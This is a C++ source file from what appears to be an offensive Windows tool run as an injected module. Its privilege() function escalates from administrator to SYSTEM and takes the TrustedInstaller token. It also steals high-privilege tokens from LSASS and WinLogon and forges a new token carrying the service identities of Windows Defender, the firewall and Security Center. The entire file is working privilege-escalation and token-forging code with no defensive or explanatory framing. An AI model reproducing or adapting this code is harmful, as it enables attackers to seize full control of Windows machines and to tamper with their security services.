#include "pch.h"
#include "privilege.h"
#include "token_utils.h"
#include "system_token.h"
#include "ti_token.h"
#include "token_stealer.h"
#include "token_forge.h"
#include <vector>
#include <string>
#include <iostream>

namespace {

const std::vector<std::wstring> targetServices = {
        L"NT SERVICE\\TrustedInstaller",
        L"NT SERVICE\\WinDefend",
        L"NT SERVICE\\WdNisSvc",
        L"NT SERVICE\\SecurityHealthService",
        L"NT SERVICE\\mpssvc",
        L"NT SERVICE\\wscsvc",
        L"NT SERVICE\\BFE"
};

} // namespace

HANDLE privilege() {
    // 1. Check elevation. The loader may intentionally run with the user's
    // normal token on Windows 11. Do not pop UAC from inside the injected
    // module; the caller falls back to a shell created with the current token.
    if (!IsRunAsAdmin()) {
        return NULL;
    }

    // 2. Enable SeDebugPrivilege.
    if (!EnableDebugPrivilege()) {
        return NULL;
    }

    // 3. Admin -> SYSTEM (duplicating existing SYSTEM token).
    HANDLE hSystemToken = GetSystemTokenViaBruteForce();
    if (!hSystemToken) {
        return NULL;
    }

    if (!ImpersonateLoggedOnUser(hSystemToken)) {
        CloseHandle(hSystemToken);
        return NULL;
    }

    // 4. Use the TrustedInstaller token as the System integrity source.
    HANDLE hTIToken = GetTrustedInstallerToken();
    if (!hTIToken) {
        RevertToSelf();
        CloseHandle(hSystemToken);
        return NULL;
    }

    std::vector<BYTE> trustedInstallerIntegrityBuffer;
    PSID trustedInstallerIntegritySid = nullptr;
    if (!GetTokenIntegritySid(
            hTIToken,
            trustedInstallerIntegrityBuffer,
            &trustedInstallerIntegritySid) ||
        !IsSystemIntegritySid(trustedInstallerIntegritySid)) {
        RevertToSelf();
        CloseHandle(hTIToken);
        CloseHandle(hSystemToken);
        return NULL;
    }

    // 5. Scan and steal high-privilege tokens (LSASS/WinLogon) with SeCreateTokenPrivilege.
    std::vector<HANDLE> stolenTokens = ScanAndStealTokens();
    if (stolenTokens.empty()) {
        RevertToSelf();
        CloseHandle(hTIToken);
        CloseHandle(hSystemToken);
        return NULL;
    }

    // Impersonate a token with SeCreateTokenPrivilege to perform NtCreateToken.
    if (!ImpersonateLoggedOnUser(stolenTokens.back())) {
        for (HANDLE h : stolenTokens) {
            CloseHandle(h);
        }
        RevertToSelf();
        CloseHandle(hTIToken);
        CloseHandle(hSystemToken);
        return NULL;
    }

    // 6. Resolve SIDs for target services.
    std::vector<PSID> injectedSIDs;
    for (const auto& svc : targetServices) {
        PSID pSid = GetSidForService(svc);
        if (pSid) {
            injectedSIDs.push_back(pSid);
        }
    }

    // 7. Forge the token with target service SIDs injected.
    HANDLE hCurrentToken = NULL;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS, &hCurrentToken);

    HANDLE hForgedToken = ForgeSystemToken(
        hCurrentToken,
        injectedSIDs,
        trustedInstallerIntegritySid);

    if (hCurrentToken) {
        CloseHandle(hCurrentToken);
    }

    // 8. Cleanup.
    for (PSID pSid : injectedSIDs) {
        LocalFree(pSid);
    }

    for (HANDLE h : stolenTokens) {
        CloseHandle(h);
    }

    CloseHandle(hTIToken);
    CloseHandle(hSystemToken);

    if (!hForgedToken) {
        RevertToSelf();
        return NULL;
    }

    // Impersonate the newly forged token.
    if (!ImpersonateLoggedOnUser(hForgedToken)) {
        CloseHandle(hForgedToken);
        RevertToSelf();
        return NULL;
    }

    return hForgedToken;
}
